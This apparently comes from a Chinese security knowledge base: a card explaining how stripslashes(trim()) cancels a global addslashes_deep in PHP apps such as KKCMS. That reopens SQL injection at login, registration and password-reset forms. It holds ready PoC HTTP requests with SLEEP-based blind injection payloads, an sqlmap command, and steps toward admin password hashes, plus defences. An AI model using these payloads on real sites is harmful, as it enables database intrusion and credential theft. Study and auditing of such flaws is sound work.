---
id: web-generic-sqli-stripslashes-cancel-addslashes
title: stripslashes(trim()) 抵消全局 addslashes：登录/注册/找回密码处单引号重新逃逸的 SQL 注入
type: scenario
domain: web
path: web/generic/sqli
technique: stripslashes-cancel-addslashes-sqli
aliases:
- stripslashes 绕过 addslashes
- 转义被抵消 SQL 注入
- addslashes_deep 失效
- 全局转义后再 stripslashes
- KKCMS SQL 注入
tags:
- php
- sqli
- addslashes
- stripslashes
- global-filter
- code-audit
- mysql
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V807
  verified_at: '2026-11-15T07:47:46+08:00'
  notes: 已对照原文及 47 图核对：system/library.php 全局 addslashes_deep + wap/login.php reg/ucenter/repass.php 的 $username=stripslashes(trim($_POST['name'])) 再拼入 where u_name='$username' 与卡片一致；img38 sqlmap 截图确认 wap/login.php name 为 time-based blind 并列出库名，img48 repass 请求（name=1' AND (SELECT 3775 ...) AND 'XUOn'='XUOn）Burp 计时约 25 秒。未验证点：注册入口 payload 按原文 sqlmap 截图原样记录（name=2 AND ... 无前导引号），与源码引号包裹上下文存在不一致，已在卡片补充『实际手工发送需补 2' 闭合』说明；原文作者自述其 sqlmap 未跑出 repass 数据，成功依据引用他人的延时截图。dedup 除自身外均 related/new，非同链；无受影响版本标注。
---

## 一句话结论

应用在统一入口对 GET/POST/COOKIE 全部执行 `addslashes_deep` 防注入，但部分业务代码又把参数写成 `$username = stripslashes(trim($_POST['name']))` 再拼进单引号包裹的 SQL；`addslashes` 加上的反斜杠被 `stripslashes` 原样去掉，等于完全没有转义，攻击者提交单引号即可闭合字符串做时间盲注（KKCMS 的注册、找回密码等入口均存在）。

## 原理

- **转义的顺序与抵消**：`addslashes` 在 `'`、`"`、`\`、NUL 前加反斜杠；`stripslashes` 的作用正是删除这些反斜杠。若同一参数先被全局 `addslashes_deep` 转义，随后代码又调用 `stripslashes(trim(...))`，两步叠加后参数恢复成用户原始输入，`'` 重新可闭合 SQL 字符串。
- **为什么常见**：老式 PHP 程序把 `addslashes_deep` 放在 `inc.php`/`library.php` 全局执行，业务层为了「兼容魔术引号」或处理换行/空格又习惯性调用 `stripslashes(trim())`，开发者以为仍在转义，实际上把防护拆掉了。
- **与数字型上下文的区别**：本类是「有引号包裹但转义被撤销」，payload 需要单引号闭合；另一类「无引号数字型上下文」则根本不需要引号，`addslashes` 无论是否被抵消都无效。
- **危害**：可做时间/布尔盲注读库表字段，进一步读管理员口令或写文件/提权，取决于数据库权限。
- **边界**：如果参数虽经 `stripslashes` 但随后又用参数化查询/二次转义，或数据库层有 WAF 拦截单引号，则不可利用；`stripslashes` 只影响反斜杠，不影响其他过滤。

## 触发条件

- PHP 应用全局启用了 `addslashes` 类转义（`get_magic_quotes_gpc()` 为假时手动转义）。
- 同一参数在拼接 SQL 前又经过 `stripslashes`（常与 `trim` 连用）。
- SQL 语句中该参数被单/双引号包裹，且无参数化查询。
- 参数可通过 GET/POST 控制，且入口无需登录或攻击者可注册/访问。

## 利用步骤

1. 审计/黑盒定位同时出现全局转义与 `stripslashes(trim($_POST[...]))` 的入口（登录、注册、找回密码、激活等最常见）。
2. 确认 SQL 拼接方式与包裹引号：如 `select u_id from xtcms_user where u_name='$username'`。
3. 先用单引号触发报错/页面差异，再构造时间盲注 payload（保持引号闭合后的表达式合法）。
4. 用 Burp 保存请求为文件，交给 sqlmap 指定参数与注入技术；或手工按响应延时确认。
5. 读出库名/表名/管理员口令哈希，结合弱口令或后台其他漏洞扩大权限。

## PoC

注册入口（参数 `name` 被 `stripslashes(trim())` 处理后拼入 `where u_name='$username'`），时间盲注 payload：

```http
POST /wap/login.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<session>

reg=1&name=2 AND (SELECT 6633 FROM (SELECT(SLEEP(5)))yLdx) AND 'TBun'='TBun
```

找回密码入口（`name` 同样被 `stripslashes(trim())` 后拼入 `where u_name='$username' and u_email='$email'`）：

```http
POST /ucenter/repass.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

name=1' AND (SELECT 3775 FROM (SELECT(SLEEP(5)))OXGU) AND 'XUOn'='XUOn&email=1@qq.com&password=111&submit=
```

对应响应出现约 5 秒延迟即确认注入（原文 repass 请求截图 Burp 计时约 25 秒）；随后可用 sqlmap `-r request.txt -p name --dbs` 或手工盲注读数据。注意：注册入口 payload 按原文 sqlmap 截图原样保留（`name=2 AND ...`）；按源码 `u_name='$username'` 的引号包裹上下文，实际手工发送需在 `2` 后补 `'` 闭合，即 `name=2' AND ...`（找回密码入口原文 payload 已带前导引号，可对照）。若目标对单引号有额外过滤，可结合反斜杠/十六进制字面量等变体。

## 变体与关联

- [[web-generic-sqli-mysql-escape-function-numeric-context-bypass]]：同属「转义函数用错/失效」，那张卡是数字型无引号上下文，根本不需要引号；本卡是有引号但转义被 stripslashes 撤销。
- [[web-generic-sqli-php-array-filter-walk-recursive-unfiltered]]：另一个「过滤器实现失误导致 addslashes 失效」的 PHP 案例（数组回调写错）。
- [[web-generic-sqli-case-sensitive-blacklist-backslash-blind-ascii]]、[[web-generic-sqli-backslash-quote-blacklist-hex-union-session-ssti]]：利用反斜杠/引号交互的邻近技巧，可参照构造盲注 payload。
- 审计要点：全局转义 + 业务层 stripslashes/trim 的组合、`get_magic_quotes_gpc` 兼容代码、历史遗留 `addslashes_deep`。

## 检测与防御

- **统一参数化查询**：PDO/MySQLi 预处理语句是根治手段；至少不要依赖 `addslashes`。
- **移除抵消逻辑**：全局转义后业务层不要再 `stripslashes`；确需去反斜杠时改用参数化或 `mysql_real_escape_string` 重新转义（且需正确连接字符集）。
- **代码审计规则**：检索 `stripslashes(`、`addslashes_deep`、字符串拼接 SQL 的组合；对注册/找回密码/激活等未登录入口重点检查。
- **WAF/检测**：监控单引号+逻辑表达式、`SLEEP(`、`BENCHMARK(` 等盲注特征；关注异常响应时延与同一 IP 大量注册/找回密码请求。
- **响应**：确认注入后检查是否已读取用户/管理员数据、是否写入后门；轮换数据库与管理员凭据并排查持久化。
